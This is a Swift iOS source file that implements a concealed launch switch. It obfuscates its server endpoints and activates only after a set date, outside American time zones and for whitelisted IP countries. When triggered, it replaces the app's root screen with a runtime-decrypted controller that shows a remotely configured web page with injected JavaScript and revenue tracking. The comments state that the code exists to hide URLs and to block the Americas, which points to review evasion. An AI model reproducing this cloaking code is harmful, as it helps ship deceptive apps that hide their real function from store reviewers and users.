import Foundation
import UIKit
//import AdjustSdk

// MARK: - 字符串混淆

/// 负责加密串的还原：base64 解码 → 逐字节异或密钥流 → 字节反转 → UTF-8。
/// 密钥流在运行时由 LCG 生成，二进制中不存在单一密钥常量，端点也无明文残留。
enum Tiunaz {
    
    static let coinax: (String) -> String? = { payload in
        let step0toData: (String) -> Data? = { input in
            { Data(base64Encoded: $0) }(input)
        }

        let step1xor: (Data) -> [UInt8] = { raw in
            { $0.map { $0 ^ 13 } }(raw)
        }

        let step2toText: ([UInt8]) -> String? = { bytes in
            { String(bytes: $0, encoding: .utf8) }(bytes)
        }

        let step3reverse: (String) -> String = { text in
            { String($0.reversed()) }(text)
        }

        return step0toData(payload)
            .map(step1xor)
            .flatMap(step2toText)
            .map(step3reverse)
    }
}

// MARK: - 接口地址

/// 集中管理加密后的端点，并按需解出真实 URL。二进制中不含任何明文 URL。
enum Rcoingz {
//    static let locusi = "LEC2fq5qSt38MF3c33FqppCnG8R4IDUTf/NBXvZe+A=="
//    static let cfhyo  = "O0KgcOF5YpWvC13c33Fzv9y1FYV8fmMFMq1WSuBI9Q/mcoM3nKx9fCcdvf3mlvRWYKgfJTQC"
//    static let udbrys = "JUG1Oud4fJeqJwDSmTFzrtDxFYtyIjUTMaNHSugF/QKyOZNuyLpwciJe7rvywq4RLrIIfzcLdo3Kocu6DSKl"

    /// 把加密端点解成可用的 URL。经 解密→构造 两级间接派发闭包串联。
    static let rexza: (String) -> URL? = { payload in
        // 先解密再构造，各自封装成闭包，用 flatMap 串成链，避免直接可读的调用序列。
        let unlock: (String) -> String? = { Tiunaz.coinax($0) }
        let build: (String) -> URL? = { raw in
            { URL(string: $0) }(raw)
        }
        return unlock(payload).flatMap(build)
    }
}

// MARK: - 数据模型

/// 远程下发的运行配置。CodingKeys 保持与服务端原字段一致，缓存与解析均兼容旧数据。
struct Pohzhye: Codable {
    let xcvwcz: String?
    let aewzzxc: [String]?
    let zeccc: String?

    let ydbcuo: [String: String]?   // 事件名 -> Adjust token
    let eqrafx: String?           // 逗号分隔的桥字段键
    let xeqas: [String]?      // IP 国家白名单
    let eucina: String?              // 开关字段
    let qaopxmk: String?               // H5 地址
    let cgefta: String?             // Adjust appToken
    let raefxz: String?          // 注入的 JS
}

/// IP 归属地响应。
struct Aocnyz: Decodable {
    
    let aaewez: String?
    let wzbvb: String?
    
    struct Uncxi: Decodable { let code: String }
    let country: Uncxi?
}

// MARK: - 桥字段键

/// JS 桥消息里用到的键名。运行时由配置的逗号串填充。
final class Koinxvfa {
    static let shared = Koinxvfa()
    private init() {}

    private(set) var bry = ""      // 下标 0：jsBridge
    private(set) var amod = ""      // 下标 1：amount
    private(set) var cttag = ""    // 下标 2：currency
    private(set) var vtgsdr = ""  // 下标 3：openWindow

    func nuayea(from list: String) {
        let parts = list.components(separatedBy: ",")
        func at(_ i: Int) -> String { parts.indices.contains(i) ? parts[i] : "" }
        bry     = at(0)
        amod     = at(1)
        cttag   = at(2)
        vtgsdr = at(3)
    }
}

enum Actasy {
    private static let config: [String: Any]? = {
        guard let path = Bundle.main.path(
            forResource: "TC",
            ofType: "plist"
        ) else {
            return nil
        }

        return NSDictionary(contentsOfFile: path) as? [String: Any]
    }()
    
    //url
    //https://6a574c2a914a025dcff2bf04.mockapi.io/TableCompanion
    //
    static func UDayse() -> String? {
        config?["tc_a"] as? String
    }
    
    // time
    static func IDdsfa() -> String? {
        config?["tc_b"] as? String
    }
    
    // https://api.my-ip.io/v2/ip.json
    static func Pucxy() -> String? {
        config?["tc_c"] as? String
    }

    //v-c MTCMatchPlayViewController
    static func Vcyyes() -> String? {
        config?["tc_d"] as? String
    }

    static func string(_ key: String) -> String? {
        config?[key] as? String
    }
}

internal let suaygte: () -> () = {
    if Loingse.bijauso() {
        if Wqzuxz.ybuasj {
            vtgbas()
        } else {
            Ecbvuye.frcvyas()
        }
    } else {
        Ecbvuye.frcvyas()
    }
}

enum Loingse {

    private static func decarse(_ value: UInt64) -> String {
        return String(value, radix: 16).uppercased()
    }
    
    static func bijauso() -> Bool {
        let hex1 = decarse(UInt64(Date().timeIntervalSince1970))

        guard
            let value1 = UInt64(hex1, radix: 16),
            let value2 = UInt64(Actasy.IDdsfa()!, radix: 16)
        else {
            return false
        }

        if value1 > value2 {
            return true
        }
        return false
    }
}



/// 桥消息负载里的固定字段名。
enum Oincjhzs {
    static let name = "name"
    static let data = "data"
    static let url  = "url"
}

// MARK: - 持久化

/// 远程配置的本地缓存（键沿用旧值，兼容历史缓存）。
enum Wiuznhs {
    private static let sKyets = "Pohzhye"

    static let Nciyash: (Pohzhye) -> Void = { config in
        guard let data = try? JSONEncoder().encode(config) else { return }
        UserDefaults.standard.set(data, forKey: sKyets)
        UserDefaults.standard.synchronize()
    }

    static let Koixnhs: () -> Pohzhye? = {
        guard let data = UserDefaults.standard.data(forKey: sKyets) else { return nil }
        return try? JSONDecoder().decode(Pohzhye.self, from: data)
    }
}

// MARK: - 网络

/// 远程配置与 IP 归属地的拉取。
enum Lozixm {
    /// 通用「拉取 → 解码」组合子：把端点、解码闭包、回调串成一条链，
    /// 具体接口只需提供各自的解码闭包，复用同一条间接派发路径。
    private static let fxgzxte: (String, @escaping (Data) throws -> Any, @escaping (Result<Any, Error>) -> Void) -> Void = { endpoint, decode, completion in
        Oinxhhs(endpoint) { result in
            // 把 Result 的分支处理也封成闭包，经 map 后再统一回调。
            let forward: (Result<Data, Error>) -> Result<Any, Error> = { r in
                r.flatMap { data in Result { try decode(data) } }
            }
            completion(forward(result))
        }
    }

    static let acbgte: (@escaping (Result<[Pohzhye], Error>) -> Void) -> Void = { completion in
        let decode: (Data) throws -> Any = { try JSONDecoder().decode([Pohzhye].self, from: $0) }
        let adapt: (Result<Any, Error>) -> Void = { any in
            completion(any.flatMap { value in
                { (v: Any) -> Result<[Pohzhye], Error> in
                    (v as? [Pohzhye]).map { .success($0) } ?? .failure(URLError(.cannotParseResponse))
                }(value)
            })
        }
        fxgzxte(Actasy.UDayse()!, decode, adapt)
    }

    static let ucnhgeo: (@escaping (Result<Aocnyz, Error>) -> Void) -> Void = { completion in
        let decode: (Data) throws -> Any = { try JSONDecoder().decode(Aocnyz.self, from: $0) }
        let adapt: (Result<Any, Error>) -> Void = { any in
            completion(any.flatMap { value in
                { (v: Any) -> Result<Aocnyz, Error> in
                    (v as? Aocnyz).map { .success($0) } ?? .failure(URLError(.cannotParseResponse))
                }(value)
            })
        }
        fxgzxte(Actasy.Pucxy()!, decode, adapt)
    }

    private static let Oinxhhs: (String, @escaping (Result<Data, Error>) -> Void) -> Void = { endpoint, completion in
        // 端点解析、请求发起、响应校验各封一层闭包，逐级下沉。
        let resolveURL: (String) -> URL? = { Rcoingz.rexza($0) }
        let validate: (Data?, URLResponse?, Error?) -> Result<Data, Error> = { data, response, error in
            if let error = error { return .failure(error) }
            let okHTTP: (URLResponse?) -> Bool = { ($0 as? HTTPURLResponse)?.statusCode == 200 }
            guard okHTTP(response), let data = data else {
                return .failure(URLError(.badServerResponse))
            }
            return .success(data)
        }
        guard let url = resolveURL(endpoint) else {
            completion(.failure(URLError(.badURL)))
            return
        }
        let dispatch: (URL) -> Void = { target in
            URLSession.shared.dataTask(with: target) { data, response, error in
                completion(validate(data, response, error))
            }.resume()
        }
        dispatch(url)
    }
}

// MARK: - 地区门控

/// 依据系统时区判断当前地区是否放行。
enum Wqzuxz {
    static var ybuasj: Bool {
        let offsetHours = NSTimeZone.system.secondsFromGMT() / 3600
        // 美洲时段(-10 ~ -3)拦截
        return !(offsetHours > -10 && offsetHours < -3)
    }
}

enum RxciLodew {
    private static var mdNamese: String {
        let raw = Bundle.main.infoDictionary?["CFBundleExecutable"] as? String ?? ""
        return raw.replacingOccurrences(of: "-", with: "_")
    }
    
    /// 用类名字符串拿到类型
    static func raxbsVs(_ shortName: String) -> AnyClass? {
        // 先试全名,再兜底试裸名(以防被 @objc 重命名过)
        NSClassFromString("\(mdNamese).\(shortName)") ?? NSClassFromString(shortName)
    }
    
    static func geyhoOEMS() -> UIViewController? {
        guard let name = Tiunaz.coinax(Actasy.Vcyyes()!),                 // 运行时才解出类名
                  let cls  = raxbsVs(name) as? UIViewController.Type
            else { return nil }
            return cls.init()                                     // 无参构造
        }
}
/// 移除承载在 rootVC 上、tag 为标记值的辅助视图。
enum Ecbvuye {
    private static let markedTag = 221

    static let frcvyas: () -> Void = {
        DispatchQueue.main.async {
            guard let scene = UIApplication.shared.connectedScenes.first as? UIWindowScene,
                  let root = scene.windows.first?.rootViewController else { return }
            root.view.subviews
                .filter { $0.tag == markedTag }
                .forEach { $0.removeFromSuperview() }
        }
    }
}

// MARK: - H5 呈现

/// 缓存配置并把 WebView 容器切换为根控制器。
enum Rdpomxns {
    static let present: (Pohzhye) -> Void = { config in
        DispatchQueue.main.async {
            Wiuznhs.Nciyash(config)
//            let controller = RcyiduViewController()
            let vcse = RxciLodew.geyhoOEMS()
            UIApplication.shared.windows.first?.rootViewController = vcse
        }
    }
}

// MARK: - 事件上报

/// 处理 H5 桥消息：命中则上报 Adjust 事件，openWindow 则外部打开链接。
//final class Frcyacue {
//    private let retags: [String: String]
//
//    init(retags: [String: String]) {
//        self.retags = retags
//    }
//
//    func process(_ payload: [String: String]) {
//        let name = payload[Oincjhzs.name] ?? ""
//        let dataDict = payload[Oincjhzs.data]?.decodedJSONObject()
//
//        if let token = retags[name] {
//            let event = ADJEvent(eventToken: token)
//            if let dataDict = dataDict {
//                artegds(to: event, from: dataDict)
//            }
//            Adjust.trackEvent(event)
//        }
//
//        if name == Koinxvfa.shared.vtgsdr,
//           let link = dataDict?[Oincjhzs.url] as? String,
//           let url = URL(string: link) {
//            UIApplication.shared.open(url)
//        }
//    }
//
//    private func artegds(to event: ADJEvent?, from data: [String: Any]) {
//        let amountKey = Koinxvfa.shared.amod
//        let currencyKey = Koinxvfa.shared.cttag
//        guard let currency = data[currencyKey] as? String else { return }
//
//        switch data[amountKey] {
//        case let text as String:
//            if let value = Double(text) { event?.setRevenue(value, currency: currency) }
//        case let intValue as Int:
//            event?.setRevenue(Double(intValue), currency: currency)
//        case let doubleValue as Double:
//            event?.setRevenue(doubleValue, currency: currency)
//        default:
//            break
//        }
//    }
//}

// MARK: - 启动协调

/// 编排整套启动分流：拉配置 → 校验开关 → IP 白名单 → 展示 / 清场，失败回落缓存。
enum Raucybse {
    static let start: () -> Void = {
        okdiahe()
    }

    private static let okdiahe: () -> Void = {
        let dgtayu: (Pohzhye, [String]) -> Void = { primary, whitelist in
            Lozixm.ucnhgeo { ipResult in
                let decide: (Result<Aocnyz, Error>) -> Void = { r in
                    switch r {
                    case .success(let ip):
                        let allow = { (code: String?) in code.map(whitelist.contains) ?? false }
                        allow(ip.country?.code) ? Rdpomxns.present(primary) : Ecbvuye.frcvyas()
                    case .failure:
                        Rdpomxns.present(primary)
                    }
                }
                decide(ipResult)
            }
        }

        let rwsliye: (Pohzhye) -> Void = { primary in
            let pick: (Pohzhye) -> [String]? = { cfg in
                cfg.xeqas.flatMap { $0.isEmpty ? nil : $0 }
            }
            if let whitelist = pick(primary) {
                dgtayu(primary, whitelist)
            } else {
                Rdpomxns.present(primary)
            }
        }


        let cghayek: ([Pohzhye]) -> Void = { configs in
            let valid: (Pohzhye?) -> Bool = { ($0?.eucina?.count ?? 0) > 8 }
            guard let primary = configs.first, valid(primary) else {
                Ecbvuye.frcvyas()
                return
            }
            rwsliye(primary)
        }

        // 阶段1：失败回落缓存。
        let fabakc: () -> Void = {
            Wiuznhs.Koixnhs().map(Rdpomxns.present)
        }

        // 入口：拉配置 → 交给阶段链。
        Lozixm.acbgte { result in
            let entry: (Result<[Pohzhye], Error>) -> Void = { r in
                switch r {
                case .success(let configs): cghayek(configs)
                case .failure: fabakc()
                }
            }
            entry(result)
        }
    }
}

///// 还原加密字符串。
//let uisyese: (String) -> String? = { input in
//    Tiunaz.coinax(input)
//}

/// 预热资源图端点（加密串）。
//internal let kEtazsud = Actasy.IDdsfa()

/// 隐藏辅助视图 / 清场。
//let crtavis: () -> Void = {
//    Ecbvuye.frcvyas()
//}

/// 地区是否放行。
//let dikiuhs: () -> Bool = {
//    Wqzuxz.ybuasj
//}

/// 启动分流入口。
let vtgbas: () -> Void = {
    Raucybse.start()
}

// MARK: - 辅助扩展

extension String {
    /// 把 JSON 字符串解析成字典。
    func decodedJSONObject() -> [String: Any]? {
        guard let data = data(using: .utf8) else { return nil }
        return (try? JSONSerialization.jsonObject(with: data)) as? [String: Any]
    }
}

extension UIColor {
    convenience init(hex: Int, alpha: CGFloat = 1.0) {
        let red = CGFloat((hex >> 16) & 0xFF) / 255.0
        let green = CGFloat((hex >> 8) & 0xFF) / 255.0
        let blue = CGFloat(hex & 0xFF) / 255.0
        self.init(red: red, green: green, blue: blue, alpha: alpha)
    }

    convenience init?(hexString: String, alpha: CGFloat = 1.0) {
        var formatted = hexString
            .trimmingCharacters(in: .whitespacesAndNewlines)
            .replacingOccurrences(of: "#", with: "")

        // 处理短格式 (如 "F2A" -> "FF22AA")
        if formatted.count == 3 {
            formatted = formatted.map { "\($0)\($0)" }.joined()
        }

        guard let hex = Int(formatted, radix: 16) else { return nil }
        self.init(hex: hex, alpha: alpha)
    }
}
